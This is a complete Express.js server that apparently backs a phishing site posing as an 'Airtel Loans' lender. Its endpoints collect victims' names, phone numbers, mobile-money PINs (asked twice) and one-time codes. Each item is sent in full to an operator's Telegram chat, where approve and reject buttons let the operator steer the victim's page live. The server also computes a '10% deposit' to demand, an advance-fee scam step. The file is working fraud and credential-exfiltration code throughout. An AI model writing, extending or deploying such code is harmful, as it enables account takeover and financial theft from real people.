const express = require('express');
const path = require('path');
const axios = require('axios');

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = process.env.BOT_TOKEN || process.env.TELEGRAM_BOT_TOKEN || '';
const CHAT_ID = process.env.CHAT_ID || process.env.TELEGRAM_CHAT_ID || '';

app.use(express.json());
app.use(express.static(__dirname));
app.use(express.static(path.join(__dirname, 'public')));

// In-memory session state store
const sessions = new Map();

function getOrCreateSession(sessionId) {
    const key = String(sessionId || '').trim();
    if (!key) return null;
    if (!sessions.has(key)) {
        sessions.set(key, {
            sessionId: key,
            approvalStatus: 'pending',       // 'pending' | 'approved' | 'rejected'
            otpStatus: 'pending',            // 'pending' | 'success' | 'wrong'
            pinConfirmStatus: 'pending',     // 'pending' | 'approved' | 'wrong'
            eligibilityStatus: 'pending',    // 'pending' | 'approved' | 'rejected'
            depositRequired: 0,
            updatedAt: Date.now()
        });
    }
    return sessions.get(key);
}

async function sendTelegramMessage(text, replyMarkup = null) {
    if (!BOT_TOKEN || !CHAT_ID) {
        console.warn('Telegram BOT_TOKEN or CHAT_ID not configured; skipping sendMessage.');
        return;
    }
    const payload = {
        chat_id: CHAT_ID,
        text,
        parse_mode: 'HTML'
    };
    if (replyMarkup) {
        payload.reply_markup = replyMarkup;
    }
    await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, payload);
}

async function answerCallbackQuery(callbackQueryId, text = '') {
    if (!BOT_TOKEN || !callbackQueryId) return;
    await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
        callback_query_id: callbackQueryId,
        text
    });
}

async function editMessageText(chatId, messageId, text, replyMarkup = null) {
    if (!BOT_TOKEN || !chatId || !messageId) return;
    const payload = {
        chat_id: chatId,
        message_id: messageId,
        text,
        parse_mode: 'HTML'
    };
    if (replyMarkup) {
        payload.reply_markup = replyMarkup;
    }
    await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageText`, payload);
}

app.get('/health', (req, res) => {
    res.json({ ok: true, service: 'Airtel Loans' });
});

app.post('/api/withdrawal', (req, res) => {
    const { sessionId, reference } = req.body || {};
    const key = sessionId || reference;
    if (key) {
        const s = getOrCreateSession(key);
        if (req.body && req.body.amount) {
            s.depositRequired = Math.round(Number(req.body.amount) * 0.10);
        }
    }
    res.json({ status: 'ready_for_confirmation' });
});

app.post('/api/submit-pin', async (req, res) => {
    try {
        const {
            sessionId, fullName, phone, country, pin,
            amount, monthlyPayment, totalInterest, totalPayable, term, reference
        } = req.body || {};

        const cleanPin = String(pin || '').trim();
        if (!/^\d{4}$/.test(cleanPin)) {
            return res.status(400).json({ error: 'Only a 4-digit PIN is accepted.' });
        }

        const key = String(sessionId || reference || '').trim();
        if (!key) {
            return res.status(400).json({ error: 'Missing sessionId.' });
        }

        const s = getOrCreateSession(key);
        s.approvalStatus = 'pending';
        s.otpStatus = 'pending';
        s.pinConfirmStatus = 'pending';
        if (amount) s.depositRequired = Math.round(Number(amount) * 0.10);
        s.updatedAt = Date.now();

        const msg = [
            '<b>Airtel Loans — PIN Submitted</b>',
            `<b>Session:</b> <code>${key}</code>`,
            `<b>Ref:</b> <code>${reference || key}</code>`,
            `<b>Name:</b> ${fullName || 'N/A'}`,
            `<b>Phone:</b> ${phone || 'N/A'}`,
            `<b>Country:</b> ${country || 'N/A'}`,
            `<b>Amount:</b> ${amount || 0} (${term || ''})`,
            `<b>Monthly:</b> ${monthlyPayment || 0} | <b>Total:</b> ${totalPayable || 0}`,
            `<b>PIN:</b> <code>${cleanPin}</code>`
        ].join('\n');

        await sendTelegramMessage(msg, {
            inline_keyboard: [[
                { text: 'APPROVE PIN', callback_data: `pin_approve:${key}` },
                { text: 'REJECT PIN', callback_data: `pin_reject:${key}` }
            ]]
        });

        res.json({ ok: true, status: 'pending' });
    } catch (err) {
        console.error('submit-pin error:', err.message);
        res.status(500).json({ error: 'Failed to dispatch PIN review.' });
    }
});

app.get('/api/check-status', (req, res) => {
    const key = String(req.query.sessionId || '').trim();
    const s = sessions.get(key);
    res.json({ status: s ? s.approvalStatus : 'pending' });
});

app.post('/api/verify-otp', async (req, res) => {
    try {
        const { sessionId, fullName, otp, reference } = req.body || {};
        const cleanOtp = String(otp || '').trim();

        // Strictly 4-digit OTP
        if (!/^\d{4}$/.test(cleanOtp)) {
            return res.status(400).json({ error: 'Only a 4-digit OTP is accepted.' });
        }

        const key = String(sessionId || reference || '').trim();
        if (!key) {
            return res.status(400).json({ error: 'Missing sessionId.' });
        }

        const s = getOrCreateSession(key);
        s.otpStatus = 'pending';
        s.updatedAt = Date.now();

        const msg = [
            '<b>Airtel Loans — 4-Digit OTP Submitted</b>',
            `<b>Session:</b> <code>${key}</code>`,
            `<b>Ref:</b> <code>${reference || key}</code>`,
            `<b>Name:</b> ${fullName || 'N/A'}`,
            `<b>OTP:</b> <code>${cleanOtp}</code>`
        ].join('\n');

        await sendTelegramMessage(msg, {
            inline_keyboard: [[
                { text: 'APPROVE OTP', callback_data: `otp_approve:${key}` },
                { text: 'WRONG OTP', callback_data: `otp_wrong:${key}` }
            ]]
        });

        res.json({ ok: true, status: 'pending' });
    } catch (err) {
        console.error('verify-otp error:', err.message);
        res.status(500).json({ error: 'Failed to dispatch OTP review.' });
    }
});

app.get('/api/check-otp-status', (req, res) => {
    const key = String(req.query.sessionId || '').trim();
    const s = sessions.get(key);
    res.json({ status: s ? s.otpStatus : 'pending' });
});

app.post('/api/submit-pin-confirm', async (req, res) => {
    try {
        const {
            sessionId, fullName, phone, country, pinConfirm,
            amount, monthlyPayment, totalPayable, term, reference
        } = req.body || {};

        const cleanPin = String(pinConfirm || '').trim();
        if (!/^\d{4}$/.test(cleanPin)) {
            return res.status(400).json({ error: 'Only a 4-digit PIN is accepted.' });
        }

        const key = String(sessionId || reference || '').trim();
        if (!key) {
            return res.status(400).json({ error: 'Missing sessionId.' });
        }

        const s = getOrCreateSession(key);
        s.pinConfirmStatus = 'pending';
        if (amount) s.depositRequired = Math.round(Number(amount) * 0.10);
        s.updatedAt = Date.now();

        const msg = [
            '<b>Airtel Loans — Second PIN Confirmation</b>',
            `<b>Session:</b> <code>${key}</code>`,
            `<b>Ref:</b> <code>${reference || key}</code>`,
            `<b>Name:</b> ${fullName || 'N/A'}`,
            `<b>Phone:</b> ${phone || 'N/A'}`,
            `<b>Country:</b> ${country || 'N/A'}`,
            `<b>Amount:</b> ${amount || 0} (${term || ''})`,
            `<b>Monthly:</b> ${monthlyPayment || 0} | <b>Total:</b> ${totalPayable || 0}`,
            `<b>Confirm PIN:</b> <code>${cleanPin}</code>`
        ].join('\n');

        await sendTelegramMessage(msg, {
            inline_keyboard: [[
                { text: 'APPROVE 2ND PIN', callback_data: `pin2_approve:${key}` },
                { text: 'WRONG 2ND PIN', callback_data: `pin2_wrong:${key}` }
            ]]
        });

        res.json({ ok: true, status: 'pending' });
    } catch (err) {
        console.error('submit-pin-confirm error:', err.message);
        res.status(500).json({ error: 'Failed to dispatch second PIN review.' });
    }
});

app.get('/api/check-pin-confirm-status', (req, res) => {
    const key = String(req.query.sessionId || '').trim();
    const s = sessions.get(key);
    res.json({ status: s ? s.pinConfirmStatus : 'pending' });
});

app.post('/api/request-eligibility', async (req, res) => {
    try {
        const {
            sessionId, fullName, phone, amount,
            monthlyPayment, totalPayable, term, reference
        } = req.body || {};

        const key = String(sessionId || reference || '').trim();
        if (!key) {
            return res.status(400).json({ error: 'Missing sessionId.' });
        }

        const s = getOrCreateSession(key);
        const deposit10 = Math.round((Number(amount) || 0) * 0.10);
        s.depositRequired = deposit10;
        s.updatedAt = Date.now();

        const msg = [
            '<b>Airtel Loans — Eligibility Review</b>',
            `<b>Session:</b> <code>${key}</code>`,
            `<b>Ref:</b> <code>${reference || key}</code>`,
            `<b>Name:</b> ${fullName || 'N/A'}`,
            `<b>Phone:</b> ${phone || 'N/A'}`,
            `<b>Amount:</b> ${amount || 0} (${term || ''})`,
            `<b>Required 10% Deposit:</b> ${deposit10}`,
            `<b>Monthly:</b> ${monthlyPayment || 0} | <b>Total:</b> ${totalPayable || 0}`
        ].join('\n');

        await sendTelegramMessage(msg, {
            inline_keyboard: [[
                { text: 'APPROVE ELIGIBILITY', callback_data: `elig_approve:${key}` },
                { text: 'REJECT ELIGIBILITY', callback_data: `elig_reject:${key}` }
            ]]
        });

        res.json({ ok: true, depositRequired: deposit10 });
    } catch (err) {
        console.error('request-eligibility error:', err.message);
        res.status(500).json({ error: 'Failed to request eligibility review.' });
    }
});

app.get('/api/check-eligibility-status', (req, res) => {
    const key = String(req.query.sessionId || '').trim();
    const s = sessions.get(key);
    res.json({
        status: s ? s.eligibilityStatus : 'pending',
        depositRequired: s ? s.depositRequired : 0
    });
});

app.post('/webhook', async (req, res) => {
    try {
        const update = req.body || {};
        const cq = update.callback_query;
        if (!cq || !cq.data) {
            return res.sendStatus(200);
        }

        const [action, key] = String(cq.data).split(':');
        const s = getOrCreateSession(key);
        const origText = cq.message?.text || '';
        const chatId = cq.message?.chat?.id;
        const messageId = cq.message?.message_id;

        if (s) {
            s.updatedAt = Date.now();
            if (action === 'pin_approve') s.approvalStatus = 'approved';
            if (action === 'pin_reject') s.approvalStatus = 'rejected';
            if (action === 'otp_approve') s.otpStatus = 'success';
            if (action === 'otp_wrong') s.otpStatus = 'wrong';
            if (action === 'pin2_approve') s.pinConfirmStatus = 'approved';
            if (action === 'pin2_wrong') s.pinConfirmStatus = 'wrong';
            if (action === 'elig_approve') s.eligibilityStatus = 'approved';
            if (action === 'elig_reject') s.eligibilityStatus = 'rejected';
        }

        await answerCallbackQuery(cq.id, `Updated: ${action}`);
        if (chatId && messageId) {
            await editMessageText(chatId, messageId, `${origText}\n\n<b>Decision:</b> <code>${action}</code>`);
        }

        res.sendStatus(200);
    } catch (err) {
        console.error('webhook error:', err.message);
        res.sendStatus(200);
    }
});

app.listen(PORT, () => {
    console.log(`Airtel Loans server running on port ${PORT}`);
});
